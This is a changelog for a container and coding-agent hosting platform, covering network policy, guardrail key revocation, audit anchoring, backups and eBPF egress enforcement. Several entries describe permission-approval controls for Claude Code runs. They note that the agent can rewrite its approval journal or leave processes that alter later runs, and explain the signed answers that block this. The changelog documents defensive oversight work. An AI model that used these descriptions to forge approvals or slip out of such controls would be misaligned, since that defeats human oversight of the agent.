- Native network Tenant creation through CLI, REST, gRPC and Host MCP (#3165), with Provider-derived membership/source queries and an authenticated capability endpoint. The existing required NIC Guard runs before first Start; failed cleanup reports the retained stopped instance. Explicit shared-Tenant creation stays admin-only; a non-admin create that names no network Tenant keeps the legacy un-tenanted path unless the operator arms `CONTAINARIUM_NATIVE_ACCOUNT_TENANCY`, and a non-admin request that names a Tenant is refused. An admin-created box for a user lands in the bare `<user>` domain while an armed account-namespace create lands in `account:<user>`; Guard ACLs and eBPF tenant IDs keep those identities distinct. Account egress inherits a bare-user policy only when no explicit account egress policy exists; ingress is never inherited across domains.
- Atomic cross-Tenant ingress edits gain a typed client surface: `GetNetworkPolicy`/`PatchTenantAccess` on both transports, CLI `network-policy access` and the Host MCP `patch_tenant_access` tool go through typed protobuf requests instead of hand-rolled REST JSON.
- **Guardrail signer revocation and race-free policy edits, server side** (part of #2729). The stored guardrail policy has a `revoked_signers` list next to `trusted_signers` and outside the rules, so `policy_hash` does not change. Every attestation signed by a revoked key fails with `ErrRevokedSigner`, whatever its `attested_at`, and the error names the key id, the revocation time and the reason. Revocation goes through the admin-only, audited `SetGuardrailPolicy`. It is permanent: a Set that drops or changes a stored revocation gets `FAILED_PRECONDITION`, and a revoked key cannot be trusted again (`INVALID_ARGUMENT`). The server stamps `revoked_at`. `SetGuardrailPolicyRequest` has an optional `expected_revision`. When it does not match the stored revision the Set is `ABORTED` and nothing changes, so a read-edit-write cannot overwrite a concurrent change. A new `GuardrailTrustBundle` message (signers and revoked keys) is the offline verifier's input. Rotating a key means adding the new signer and keeping the old one, and attestations from both verify. Sealed Proof Packs and audit anchors hold digests only, so neither is affected. Key custody stays out of scope. The CLI verbs are in the next entry.

- **`guardrail signer rotate|revoke|bundle` and `guardrail verify --trust-bundle`** (#2729, CLI half; merged in #3206). `containarium guardrail signer rotate --add <pub> [--label]` adds a trusted signer and keeps the old ones, so attestations they signed keep verifying; retiring the old key is a separate `containarium guardrail signer revoke <key-id> --reason ...`, which moves the key to `revoked_signers` and drops it from `trusted_signers`. Both are admin-only read-edit-writes over `SetGuardrailPolicy` that send `expected_revision`, so a concurrent change makes the write `ABORTED` instead of being overwritten. `guardrail signer bundle [--out <file>]` exports the server's `GuardrailTrustBundle` (trusted signers and revoked keys) as protojson for any authenticated caller, and `guardrail verify --trust-bundle <file>` checks an attestation offline against it: a revoked key fails with `ErrRevokedSigner` naming the key id, revocation time and reason, a key not in the bundle fails as untrusted. `--trust-bundle` and `--public-key` are mutually exclusive, and both are ignored with a warning when a server policy is in force. No MCP tool writes the guardrail policy, so there is no MCP wrapper; the `guardrail_policy_get` read tool already lists revoked keys. Key custody stays out of scope: the signing key remains a file on the data owner's machine. See "Signer rotation and revocation" in `docs/architecture/guardrail-inbound-and-server-policy.md`.

- **Audit anchors can be stamped by an RFC 3161 timestamp authority** (#2728). Set `CONTAINARIUM_AUDIT_ANCHOR_TSA_URL` and `CONTAINARIUM_AUDIT_ANCHOR_TSA_TRUST_BUNDLE` (a PEM bundle of the TSA's root certificates) on the daemon; there is no built-in TSA. After the local anchor file is written, each checkpoint's record is stamped with a random 64-bit nonce and `certReq`, and the token is stored as `<anchor-path>.tsa/<checkpoint>.tsr` only after it verifies against the bundle with the hash and nonce sent. A TSA that is down, refuses, or returns a bad token leaves the local record, stores nothing, and is retried on the next tick. It combines with `CONTAINARIUM_AUDIT_ANCHOR_BUCKET`; the external sinks are now written independently, so one failing does not skip the other. `containarium audit verify-anchor --anchor-tsa-trust-bundle <pem>` (default: the same variable) fails on a token that does not verify, is not signed by a TSA chaining to the bundle at the token's time, covers a different record than the local file (an edited line), or has no local record; it warns, exit 0, for checkpoints with no token. No CRL/OCSP revocation check is made. New Go dependencies: `github.com/digitorus/timestamp` and `github.com/digitorus/pkcs7`. See "Anchoring to a timestamp authority" in the operator security runbook.

- **Every backup RPC now has a recorded, tested scope decision** (#2401). `TestBackupRPCScopeDecisions_CoversEveryRPC` fails when `BackupService` gains an RPC without an entry in the decision table, and `TestBackupRPCScopeDecisions_Enforced` checks that each RPC, including whole-box `CreateBackup`, rejects a token missing its scope and rejects another tenant's data. No enforcement bug was found. `docs/DB-BACKUP-OPERATIONS.md` states that the verifier token can also create, restore, delete and prune its own tenant's backups.

- **CSI snapshot backup API contract** (#3168): add `BACKUP_DESTINATION_SNAPSHOT` for BOX-scope Kubernetes data-PVC backups and document source-box restore semantics. Runtime support follows separately.
- **TaskGraph nodes can require minimum measured local-host capabilities** (refs #681, #2805). Optional typed CPU-core, total-RAM and validated-GPU requirements are checked against the local capability profile before any node is dispatched, then checked again at dispatch. Constrained nodes stay on the local backend; explicit remote backends, incompatible pools, unknown profiles and unmet requirements are rejected. Existing box limits/admission and graphs without resource requirements retain their behavior.

- **A waiting `code run --approvals ask` request is pushed to your phone through ntfy** (#2185). New `NotifyService` (`PUT|GET|DELETE /v1/notify/channel`, `POST /v1/notify/channel/test`) and `containarium notify set ntfy --ntfy-server <url> --topic <topic> [--token-file <path> | --token-stdin] [--redact-command]`, `notify show`, `notify delete`, `notify test`. The daemon sends the push itself: every 5 s it reads the input journal of each live run on the box of every user with a channel, so the push arrives with the laptop closed. The access token is stored as a broker-only tenant secret (`CONTAINARIUM_NOTIFY_NTFY_TOKEN_<random>`, a new one per token, which the channel switches to in one write, so a failed update keeps the previous server and token), never delivered to a box and never returned; it is read from a file or stdin, never a flag, and needs an https server. The push carries the box, the run, the tool, for Bash its command (escaped, at most 200 characters), and the expiry; for every other tool only its name, so no file contents or other tool input leave the box. `--redact-command` drops the command too. The first request of a run is pushed on the poll that finds it (within 10 s when the ntfy server answers promptly); requests within 30 s of that push go out together with a count once the window passes, and none is dropped while a run's request and response lines fit in the 256 KiB the daemon reads (one closed before its push is not sent). Delivery is at least once: after a daemon restart, still-open requests are pushed again. The daemon never follows a redirect from the ntfy server and refuses loopback, link-local and metadata addresses; private, CGNAT, benchmarking (RFC 2544) and ULA addresses are refused unless the operator lists the network in `CONTAINARIUM_NOTIFY_ALLOWED_CIDRS` (for a self-hosted server). The flag is `--ntfy-server`, not `--server`, which stays the daemon address. Needs a daemon started with `--app-hosting` (its Postgres and tenant secrets store). No action buttons yet. See `docs/NOTIFY-NTFY.md`.

- **Answer a run's permission requests from the CLI: `code pending`, `code answer`, and inline in `code attach`** (#2184). New RPCs `ListRunInputs` (`GET /v1/containers/{username}/code-runs/{run_name}/inputs`), `AnswerRunInput` (`POST .../inputs/{request_id}:answer`) and `GetRunApprovalKey` (`GET /v1/containers/{username}/code-runs:approval-key`), with the box-run access rules (`ssh:write`, box owner or collaborator). `containarium code pending <box>` lists open requests (id, age, time left, prompt) and the run's counts; `containarium code answer <box> <request_id> allow|deny` answers one. Answering a request that is already closed or expired changes nothing, prints how it was closed, and exits non-zero; so does an answer the run has not reported taking within a few seconds (the report comes from the journal, which the agent can write, so a success is the run's word, not proof). `code attach` (and `code run --approvals ask` itself) print new requests to stderr and take `a` or `d` + Enter when stdin is a terminal. MCP tools `code_pending` and `code_answer` call the same functions. The daemon signs answers with a per-box Ed25519 key derived from its JWT secret; `code run --approvals ask` now gets the public key from the daemon, so it needs `--server`. Rotating the JWT secret leaves requests open at that moment unanswerable; they expire into a deny. The signature also binds the SHA-256 of the tool and its complete input as the answering command showed them, and the box checks it against the tool call it holds in memory: the journal is writable by the agent, so a request rewritten there is never what gets allowed, and an allow permits exactly the input that was shown. Each request line now carries the complete input (`input`) next to the one-line `prompt`; an input over 16 KiB is denied at once (`too_large`), since it cannot reasonably be read before an allow. `code answer` prints the prompt, the raw tool and the complete input before sending and asks `allow? [y/N]` at a terminal; without one, an allow needs `--yes` and is then signed for the request current at that moment, unseen. A deny is sent without asking. If the request changes between printing and sending, nothing is sent. Inline answers in `code attach` bind the request as last printed, complete input included, and a changed request is printed again. The MCP `code_answer` tool takes the `tool` and `input` from `code_pending` (whose output now ends with the same data as JSON) and refuses if the request has changed. The daemon refuses to read a journal over 8 MiB (`RESOURCE_EXHAUSTED`; the read itself is bounded, so a journal growing during the read is refused too) or with more than 20000 lines, and does not list a request past its expiry as open. Not supported yet: Kubernetes-backed boxes, like the other box-run RPCs. Needs an agent-box with the prompt-bound answer format (probe `approval-mcp ok v2`); the one from #2183 is refused at start.

- **`code run --approvals ask` pauses a Claude Code run on a permission request instead of refusing it** (#2183). A tool call that needs a permission goes to a new `agent-box approval-mcp` mode (Claude Code's `--permission-prompt-tool`), which journals an `input_request` (`request_id`, `kind: permission`, the tool and its command or path, `options: [allow, deny]`, `default: deny`, `expires_at`) to `<run>.input.jsonl` beside the run's log. It then blocks until a signed answer arrives or `--approval-timeout` (default 30m) expires it into a deny, journaling the outcome. `code status` and the `code_status` MCP tool report `state: waiting_input` with the open requests and a per-run count (allowed, denied, expired, cancelled, open). An answer counts only with an Ed25519 signature under the box's approval key, held by the daemon (see the #2184 entry): `code run` passes only the public key to the approval process, on its command line, so the box holds no secret and nothing on it can forge an answer. Out of scope: a process an agent leaves running on the box can change the box's own Claude Code setup (its binaries, its settings) for later runs. On pi and Codex, which have no permission hook here, the run starts unchanged, with a warning and a journal note. `--approvals deny` (the default) leaves the run command byte-identical. When a run name is reused, the previous run's journal and answers rotate aside with its log (`<run>.<start>.input.jsonl`), so `code status` never reports one run's requests as another's. Run names outside agent-box's plain-name set (letters, digits, `-`, `_`, `.`) are refused with `--approvals ask` before anything on the box is touched. Needs an agent-box with the new mode on the box; an older one is refused at start.

- **`SetSSHKeys` replaces a box user's authorized SSH keys** (#2945). `PUT /v1/containers/{username}/ssh-keys` (also `containarium ssh-keys set <box> --key-file ...` and the `set_ssh_keys` MCP tool) makes the host-side `authorized_keys` hold exactly the given keys, so a control plane can remove keys, not only add them. Idempotent. Every key must be a single-line public key with no options (`command=`, `from=`, `no-pty`, ...); one bad key fails the whole call with nothing written. An empty list needs `allow_empty=true` (`--empty` in the CLI), so an omitted field cannot wipe a box. The sentinel's upstream key block is always preserved and never revoked, so a caller cannot lock the platform out. Keys dropped by the call are revoked in the `ssh_keys` registry the way `RemoveSSHKey` does (only an entry this account owns; see #3187 and #3217); the sentinel is told to resync. Authorization is the same as `AddSSHKey` (`ssh:write` plus tenant access). Keys to drop are revoked before the file changes, so a registry failure leaves the file untouched and a retry repeats the revocation. The file is rewritten with regenerated canonical lines (comments reduced to a safe charset; unparseable and comment lines dropped), limited to 100 keys of 8 KB, and one per-user lock now serializes add, remove, set, the sentinel-key rewrite and the account-creation key writers. Registry revoke/register run inside that lock with a 10 s timeout.

- **Choose which SDLC skill sets a coding-agent box gets** (#3048). The `coding-agent` recipe has a new `skill_sets` parameter and `containarium code install` a new `--skill-sets` flag: a comma-separated list of set ids (`sdlc`, `qa`), `all` (the default, today's behaviour) or `none`. The set ids and the namespaces each covers are defined once, in `set.<id>=` lines in `pkg/core/sdlcskills/sdlc-skills.lock`, and the bundle build fails if a namespace is in no set or in two. `scripts/install-sdlc-skills.sh` honours `SKILL_SETS`: it resolves the ids through the lock (whose digest must match the verified tarball), extracts only those namespaces plus `_shared/`, and an unknown id fails naming the known ids. Narrowing the list on a re-run removes the dropped sets, `none` removes everything the installer owns, and an unchanged list leaves the tree identical. Deprecated: recipe parameter `sdlc_skills` (`false` is `none`) and `--no-sdlc-skills` (now `--skill-sets none`) stay for one release and then go. A `release` whose installer predates skill sets (or has none) fails a narrowed request rather than installing everything or nothing; `all` and `none` keep working against it (skipped, as `sdlc_skills=false` was). The lock supports multiple pinned `[source]` sections and the builder emits one deterministic `<source>-skills.tar.gz` per requested source; every build inspects all sources and rejects namespace collisions before writing an asset. The old flat single-source lock and the default `sdlc` build invocation remain compatible.

- **Find which box connected to a destination, across boxes** (#2884). `QueryTrafficHistory` now accepts an empty `container_name` (also `GET /v1/traffic/history`): the query spans every box on the backend and each row names its box. Because that discloses other tenants' history it needs the admin role, an explicit `start_time`, and a window of at most 7 days (both ends inclusive). The response carries a new `oldest_record_time`, so an empty result tells "nothing matched" from "nothing collected", and a host that is not persisting traffic history now answers `FAILED_PRECONDITION` instead of an opaque error. New `containarium traffic find --from <t> [--to <t>] [--dest-ip <ip>] [--dest-port <p>]`; `containarium traffic history` gains `--dest-ip`, `--dest-port`, `--from` and `--to` (RFC3339). Not included: a way to see whether the collector is running other than the oldest-record time.

- **`GetNetworkPolicyStatus` reports whether a tenant runs the host default or a stored policy** (#2996). `NetworkPolicyStatus` has a new `policy_source` field (`NetworkPolicySource`: `HOST_DEFAULT`, `STORED`, or `UNSPECIFIED`). `HOST_DEFAULT` means the tenant has no stored policy and runs the host's default egress allow-list; `STORED` means a policy set through `SetNetworkPolicy`. It is `UNSPECIFIED` when nothing is loaded for the tenant, or when the host's default posture is off and the tenant has no stored policy. Additive. `containarium network-policy status` prints a `policy-source:` line. `PlanNetworkPolicy` still does not subtract the default allow-list for a tenant with no stored policy, and its note says so.

- **A client can verify a sealed Proof Pack through the daemon: `ProofPackService.VerifyProofPack`** (part of #3064). New RPC (`POST /v1/proof-packs/verify`, admin role or explicit `audit:read` scope, as `/v1/audit/logs`; at most 4 run at once) that runs the same check as `containarium proof-pack verify` and returns `ok`, a typed verdict (`OK`, `MISMATCH`, `SEAL_PURGED`, `SEAL_NOT_FOUND`, `CHAIN_BROKEN`), the first differing step or header, and on success the chain tip id and hash to compare with the external anchor. The pack is bounded at 32 steps and 4 MiB. `containarium proof-pack verify <pack> --server <addr>` calls it; without `--server` on the command line it still reads Postgres directly, as before. A daemon's "ok" is weaker than verifying offline (see `docs/PROOF-PACK.md`). The anchor reference is not returned yet.

- **CI checks that a box with enforce on answers connections opened into it** (#2618). `scripts/netpolicy-inbound-reply-e2e.sh` is a new step in the split-egress e2e job. It opens TCP and ICMP connections from the bridge gateway and from a second tenant into a box with an empty allow-list and enforce on, and asserts the box can answer. It also asserts that connections the box opens itself are still dropped. Every probe first runs in log_only as a positive control. This guards the fix for replies to inbound connections (#3163, #3184); the packet-level checks for it are in the ebpf-load lane.
- **`GetTrackerStatus` reports the credential kind as a typed enum** (#2993). `GetTrackerStatusResponse` has a new `credential_kind` field (`TrackerCredentialKind`: `PROJECT`, `GROUP`, `PERSONAL`, or `UNSPECIFIED`), next to the unchanged `credential_breadth`. A GitLab group token and a personal token are both `BROAD` but now tell apart. GitLab fills it from the `GET /user` call the adapter already makes: a bot named `project_*` is `PROJECT`, a bot named `group_*` is `GROUP`, a non-bot account is `PERSONAL`. It is `UNSPECIFIED` when that call fails or the bot name has neither prefix. GitHub reports `PERSONAL` for a `ghp_` classic PAT only; fine-grained PATs and App installation tokens stay `UNSPECIFIED` because the token does not show whether they cover one repository or many. `containarium tracker status` prints a `kind:` line.

- **Creates and snapshots are refused on a storage pool past its headroom floor** (part of #3128, from #3043). A pool that fills to 0 B stops Incus, then core Postgres, then the daemon. Once a pool is at or past its floor (default 95% used, as Incus reports it), the daemon refuses container creates and every snapshot it takes on that pool with `ResourceExhausted` and an error naming the pool, its fill, the floor and the headroom left. This covers `CreateContainerSnapshot` (nightly `backup-*` snapshots included, when they go through it) and the sync-point snapshots of `MoveContainer`. Behaviour change: on a pool already at 95% or more, these operations now fail where they used to proceed, and a move off a full pool is refused too. Set a different floor per pool with the repeatable daemon flag `--pool-headroom-floor=<pool>=<percent>` (whole percent 86 to 99, above the 85% nearly-full mark; a bad value stops the daemon at startup). The check reads the capacity monitor's last sample and never calls Incus; if a pool's size has never been read, the request goes through and a `WARN` line is logged. Host status and the built-in alert keep their fixed 85%/95% thresholds. `containarium info` now flags a pool at 85% or more as `WARNING: pool nearly full` (previously `WARNING`).
### Fixed

- **`golang.org/x/net` v0.62.0** (#3205), clearing GO-2026-6866 and GO-2026-6860, which had turned the `govulncheck` gate red on `main`. GO-2026-5932 (`golang.org/x/crypto/openpgp`, no fix published) is reported at module level only; the code does not call it, and the gate tolerates findings without a fix.

- **`deploy-binary.sh` sentinel health check now watches for a crash after start** (part of #3108). On the sentinel (no health URL) the check passed on the first poll, right after `systemctl start`. It now requires the unit to stay active for the whole `HEALTH_TRIES` x `HEALTH_INTERVAL` window (default 30s), so a binary that crashes a moment later is rolled back. A successful sentinel deploy always takes the full window. `HEALTH_TRIES` and `HEALTH_INTERVAL` are validated (integers, `HEALTH_TRIES` at least 1) and a bad value stops the deploy before the host is touched, so the gate cannot pass without probing. The rollback test covers the sentinel path (healthy stays, crash after start rolls back, never active rolls back). `HEALTH_TRIES` / `HEALTH_INTERVAL` are documented in the script and `docs/UPGRADE-AND-ROLLBACK.md`, including the warning that a slow-starting healthy daemon can be rolled back, and the single-quoted service and URL inputs are noted as operator env that must not contain a quote. The `.old` generation count and the gcloud/IAP exit-code check are still open.

- **`code status` and the `code_status` MCP tool read the whole approval journal** (#3182). They used one `read_file`, which returns at most 512 KiB, so for a run with several hundred permission requests the counts missed the later ones and a request answered past the cutoff was reported open (`state: waiting_input`). The journal is now read window by window with the offset-based read `code attach` uses, joined, then summarized, so a long journal gives the same summary as the same data read at once. The read stops past 8 MiB (the daemon's own limit for this file, which `ListRunInputs` refuses); `code status` then starts with a note that the journal was read only in part, shows the counts as lower bounds and does not list any request as open or waiting.

- **Older clients decode box-run responses from a newer daemon** (#3190). The HTTP client now drops unknown fields when decoding `ListBoxRuns`, `TailBoxRunLog`, `ListRunInputs`, `AnswerRunInput` and `GetRunApprovalKey` responses (the shared `doProto` helper included), and the MCP client does the same for the box-run responses it decodes, so a daemon that adds a response field no longer breaks a client that has not been upgraded yet.

- **Whole-box backups sweep the spill files a killed daemon leaves behind** (#3126). A whole-box backup sets excluded files' content aside in `.box-spill-*.tmp` in the backup directory; a SIGKILL or power loss left it there (ciphertext under a dead key, so a disk leak, not a disclosure). The daemon now removes stale ones at start and before each whole-box backup: regular files with that exact name, untouched for 24 hours, not owned by a running backup in the same process, never through a symlink. Another process sharing the directory is protected by the 24-hour age alone. The real-Incus lane's box backup test now covers a hard link whose content sits under an excluded directory. A new benchmark measures the spill's cost: about 133-178 microseconds per excluded file (single samples), about 350 bytes retained per excluded file at 100,000 files.

- **ZAP scans are no longer enqueued on hosts where ZAP is not installed** (#3078). A manual `TriggerZapScan` is now rejected up front with `FailedPrecondition` and the install hint, and the scheduled cycle logs one skip line; no scan run or jobs are created, so workers stop burning attempts on a guaranteed failure. ZAP is never auto-installed. Status/metric exposure and auto-resume are not part of this change.

- **Whole-box backups are serialized per box, and concurrent ones reserve space** (#3116). Two `backup create --box` runs for the same box could both pass the free-space pre-flight and together fill the backup or Incus staging directory. The pre-flight and the claim on the box are now one step: a second backup of a box that is already being backed up fails with `ABORTED` (retry when the first finishes) instead of running. Backups of different boxes still run together, but each reserves its estimated space on its filesystems until it ends, and a later pre-flight counts those reservations, so they cannot both be promised the same free space (`RESOURCE_EXHAUSTED` if there is not room for both). The reservation is the full estimate for as long as the backup runs, so a backup that would have fitted beside a running one may be refused; that is deliberate, because crediting the drop in free space would also credit other processes' writes and could admit a backup that cannot fit. The claims live in the daemon process, so an export that hangs holds its claim until the daemon restarts.

- **Daemon restarts preserve tenant-selected timezones** (#3146). Timezone setup remains part of container provisioning, with `Asia/Taipei` as the default. Startup no longer replays the `ntp` base script on existing containers; users can change their timezone without a later daemon restart resetting it. This does not recover a timezone overwritten before upgrading or change time synchronization. Explicit `install-stack <username> ntp` still reapplies the script when requested.

- **`backends profile` text output decodes protobuf JSON capacities and benchmark scores** (refs #681). Recording a profile or reading it with `--get` no longer fails on string-encoded 64-bit values returned by the daemon. Raw JSON output and the unprofiled-backend message are preserved.

- **`traffic history` with no end time returned nothing** (#2884). An unset `end_time` was read as the Unix epoch, so the window was empty. It now defaults to now.

- **Agent re-prompt follow-ups** (part of #3107, from the review of #3098). A run that edits files only through `shell_exec` (or Codex's `shell`) is now re-prompted once for its missing final message when the command is an unmistakable write (output redirection to a file, `tee`, `sed -i`, `rm`, `mv`, `cp`, `touch`, `git apply`, and the like); reads, builds and package installs do not count. Known limits: it misses `git checkout`/`restore`/`reset`/`clean`, `xargs rm`, `find -delete`, `dd of=`, nested `bash -c`, backtick substitutions and interpreters that write from their own code; it can false-positive on a backslash-escaped `>`, `$((1>2))`, `[[ 1 > 2 ]]`, an apostrophe in unquoted text (`echo don't "a > b"`) and here-document bodies; a command over 64 KB is not scanned. After a re-prompt, `artifact.json` records both turns' usage summed instead of only the follow-up's. The `mcp__` prefix is now recognised only for the agent-box server, so another MCP server's `write_file` no longer counts as a file change. Any non-blank reply counts as a final message; the runtime does not parse it. Still to verify on a deployed box: Claude session resume, the Codex second turn, and a real Gemini replay.

- **The integrity self-measurement now also digests the exec-watch BPF object** (#3120, follow-up to #3110). The exec watcher loads its object from the same `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT` setting, but the signed measurement covered only the network-policy object. While the exec watcher is running (object loaded and attached, read each heartbeat), `programDigests` now carries one more entry: `execwatch-embedded` for the bundled object (any alias), or the sibling `execwatch.bpf.o` path with a file path; the digest is of the exact bytes handed to the loader. Behaviour change: out-of-tree verifiers that reject unknown program names must accept the new entry. Nothing is added when the watcher is not running (failed load or attach, enforcer not started, object absent). The loader's accepted values are unchanged; an empty setting still selects the embedded exec object in `ResolveExecWatch` but no program in the measurement, now pinned by tests (the watcher only starts with a non-empty setting). The code comment saying the loaded bytes are "exactly what we attest" now says so per object.

- **The daemon opens its HTTP port before its startup waits and reports `degraded` on `/health` while they run** (part of #3130). Before this, the daemon waited up to 2 minutes for the core containers and up to 2 more for Postgres before it bound the port, so for about 4 minutes the tunnel client got "connection refused" and the control plane saw the backend as dead. The port is now bound before those waits. `/health` answers HTTP 200 with `"status":"degraded"` and a `reason` (`waiting for core containers`, `waiting for postgres`, `postgres unavailable`, `initialising daemon`). Every other path answers 503 with `Retry-After` until the full gateway takes over the same listener, so nothing that needs a dependency that is not ready yet is served half-initialised. After the handover `/health` reports `healthy` as before; a Postgres-less start is still reported on the policy-readiness endpoint (#2824). The reason is always one of these fixed phrases, never an error message, because `/health` needs no authentication. If the saved daemon config changes the HTTP port or turns REST off, the early listener is closed and the gateway binds the final port as before. If the port cannot be bound early, startup continues and the gateway binds it later, as before.

- **Network-policy changes are refused while the daemon runs on the in-memory fallback store** (#3131). When Postgres is configured but unreachable at startup, the network-policy store falls back to memory, and a policy change made in that window used to succeed and then vanish on the next restart. `SetNetworkPolicy`, `PatchNetworkPolicyDenyRules`, `DeleteNetworkPolicy`, `SetNetworkPolicySignature` and `DeleteNetworkPolicySignature` now return `UNAVAILABLE` with `network-policy store is degraded: running on the in-memory fallback (Postgres unavailable at startup); nothing was changed`, after the admin check and before anything is written. Reads (`Get`, `List`, `Plan`, `Status`, signature list) are unchanged. The daemon's own writers (cloud policy sync, agent-skill launch policy, auto-quarantine) still write to the in-memory store, so a degraded daemon keeps blocking a quarantined tenant's egress and restricting agent boxes. The degraded flag now lives on the network-policy service and is read on every call, so installing the Postgres store ends the refusal without a restart. Daemons without Postgres configured are unaffected. No API change.

- **`ssh-authz-plugin --ssh-authz-enforce` warns when the parent sshpiperd lacks a long enough `--login-grace-time`** (part of #3125). A binary-only rollout leaves an existing sentinel on the old sshpiperd unit, which has no `--login-grace-time`, so sshpiperd drops a login at its 30 s default while the user approves a device (cap 60 s). At startup the plugin reads the parent's command line (`/proc/<ppid>/cmdline`, Linux only) and logs a `WARN` if the flag is absent or under 70 s (the cap plus a 10 s margin). Warn-only: it never fails startup, and an unreadable command line logs a debug line. `docs/UPGRADE-AND-ROLLBACK.md` now says existing sentinels need the unit re-rendered or the startup script re-applied, with the check `ps -eo args | grep '[s]shpiperd'`. Having self-update re-render the unit is not included.

- **The cloud actuation REST client drops its pooled connection after 3 consecutive 5xx responses** (part of #3077). A heartbeat every ~30s keeps one HTTP/2 connection permanently busy, so when the control plane's origin moved behind the same hostname the connection could stay pinned to the old origin and every heartbeat and status post failed with 502 until the daemon restarted or the connection was dropped by hand. The client now flags a recycle at the third 5xx in a row (logged once, when the connections are closed); the next request closes the idle connections and redials; a success resets the count and a 4xx neither counts nor resets. `CloseIdleConnections` does not close an HTTP/2 connection with a stream in flight; the connection is recycled once the failing request has completed, and with the usual 30s heartbeat it is idle between beats, so the scenario above is covered. The client also bounds connection lifetime (#3113): after 15 minutes the next request uses a fresh transport (a new dial) while the old one finishes its in-flight requests and is then closed, so even a continuously busy HTTP/2 connection cannot stay pinned to a moved origin.

- **A box with an enforce network policy can answer connections opened toward it, and a box can no longer send from a forged source** (part of #2618, option (a)). The eBPF enforcer judges every packet a box sends on its host-veth ingress hook and kept no connection state, so a box's reply (a SYN-ACK, data, an ICMP echo reply) to a connection a peer opened *into* the box was judged as a new outbound flow and dropped under enforce with an empty allow-list — breaking reverse-proxied services and host management, and inflating deny counts in log_only. The program now keeps an `inbound_flows` LRU map, written on the veth egress hook (packets toward the box) from a validated source — any inbound TCP segment, a UDP datagram or an ICMP echo request creates or refreshes an entry, and nothing the box sends writes it (the trust is in the inbound direction; re-seeding TCP from a mid-stream segment is as sound as from a SYN and makes an LRU eviction self-healing). It is consulted on the sender hook after the virtual-patch and metadata checks (which still win and fail closed) and before the cross-tenant, intra-tenant and allow-list checks: a packet passes as a reply only with the reverse tuple and a reply shape per protocol (TCP not a fresh SYN; UDP the same 5-tuple; ICMP an echo reply carrying the request's id; ICMP errors stay judged), within a per-protocol idle timeout (TCP 4h, UDP 120s, ICMP 30s); an `inbound_reseed` counter counts TCP entries re-created mid-stream (an evicted or expired entry healing), which the daemon logs each reconcile pass as the LRU-pressure signal. Seeding is sound because the sender hook enforces **source validation** on every managed veth: it stamps each frame with `SEEN`/`VALIDATED` bits in `skb->mark` (`VALIDATED` only when the source is the veth's own `box_ip`), and the egress hook seeds only from a frame that is `SEEN`+`VALIDATED`, or that is unmarked and either the host's own (`ingress_ifindex` 0) or from a known uplink (the default-route interfaces plus `CONTAINARIUM_NETWORK_POLICY_UPLINKS`, written to a `trusted_iif` map each pass) — so a neighbour's forged SYN never seeds, whatever the neighbour's mode and whether the frame was bridged or routed, and any other unmarked frame (a veth before its first reconcile, a foreign namespace on the bridge, a rewritten mark) fails closed. The top two `skb->mark` bits are reserved on an enforcing host; a rule that writes them can only make frames untrusted. Carrying the verdict in the mark, not re-checking `skb->ingress_ifindex` at the receiving hook, is what makes this hold for routed frames and for unpoliced instances; the kernel scrubs the mark on a netns crossing, so a box cannot forge the bits. A forged source is also dropped (enforce) / logged (log_only, `network_policy.spoofed_source`) on a policed veth. `box_ip` comes from a **host-authoritative** source — the NIC's static `ipv4.address`, else the bridge's DHCP lease for its MAC when it agrees with the guest-reported address (never the guest's report alone, which root in the box controls, and never the lease alone, which a neighbour can move with a forged DHCP release/request to get the victim's real traffic flagged as spoofed); an address the host does not know leaves `box_ip` 0 (validates nothing, cannot answer inbound, never seeds; logged once per container). Lease files are read under the Incus data dir the daemon talks to. The control plane and any untenanted instance get a validate-only veth entry (marking only, never policed) so a frame without the mark can only be the host's own. The naive "judge only fresh SYNs" shortcut is **not** used (a box can send ACK-flagged segments with a payload, an exfil channel). A packet with IP options or any fragmentation is neither a seed nor a reply (fails closed); the pre-existing virtual-patch/accounting `ihl==5` gap is tracked in #3166. IPv6 passes the hook untouched (pre-existing). `box_ip` and `flags` are appended to `policy_cfg`, so an object built before this change loads unchanged (the loader fits the shorter value and detects the absent support from BTF); the daemon warns that such a host cannot serve inbound under enforce until the object is rebuilt. This half lands the map, program, loader, source validation and the host-address plumbing; the real-Incus e2e step is a follow-up.

- **The integrity self-measurement now digests the embedded network-policy BPF object** (part 1 of #3079). With `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT=embedded` (or `1`/`true`/`yes`/`on`) the heartbeat failed every time with `digest program object "embedded": open embedded: no such file or directory`, because the selector was opened as a file path. The measurement now hashes the same embedded bytes the enforcer loads, under the stable program name `embedded` for every alias. Behaviour change: on these hosts `programDigests` was never produced before, so it now carries one `embedded` entry whose value is the SHA-256 of the bundled object; hosts using a file path are unchanged. A build with no bundled object still reports an error, now naming the setting. Part 2 (peer-pki) is not changed here.

### Changed

- **`code run` reports the baseline scan when no guardrail policy is configured** (#2851). The `model traffic:` line on stderr now says `BASELINE` instead of `NOT SCANNED` in that case, because those responses get the built-in baseline scan (#2736). A configured policy with no inbound BLOCK rule still says `NOT SCANNED`. New `CODE_MODEL_TRAFFIC_SCANNING_BASELINE` value in `CodeModelTrafficScanning`; the status now comes from the same effective-policy answer as `containarium guardrail status`.
- **`GET /sentinel/peers` no longer shows pool names to unsigned callers** (#3119). The route has no request auth, and it returned each peer's `pool` and honoured `?pool=`, so any caller could read or probe pool names. A request without a valid daemon signature (the same HMAC secret that gates `/sentinel/primaries`) now gets the peers without `pool`, and `?pool=` is ignored. A validly signed request gets the previous response. Daemon peer discovery now signs its request when `CONTAINARIUM_SENTINEL_AUTH_SECRET` is set. Upgrade order: upgrade daemons before the sentinel. A daemon that is older than this change, or has no secret configured (including one that verifies the sentinel with only the ed25519 public key), receives untagged peers from an upgraded sentinel and loses pool-based placement until it is upgraded or given the secret. Operator `curl` checks of `/sentinel/peers` that read `.pool` must now be signed; the runbooks show how.

- **A slow air-gapped bundle no longer holds up the release's signatures** (#3118). On 0.119.0 `build-bundle` sat in its apt download for 46 minutes on one stalled HTTPS connection, and `sign-release` waited on it, so the whole Release stayed unsigned. `sign-release` now signs everything except the bundle as soon as the binaries and chart are uploaded; a new `sign-bundle` job signs the bundle and its `.sha256`, and a new `verify-release` job runs the whole-release check after both. `build-bundle` times out after 30 minutes and the signing jobs are bounded too. `scripts/bundle/download-deps.sh` passes `Acquire::http(s)::Timeout=30` and `Acquire::Retries=3` to apt, downloads in logged batches (`APT_BATCH_SIZE`, default 25) after printing the resolved package count, and writes the step's result and duration to the job summary.

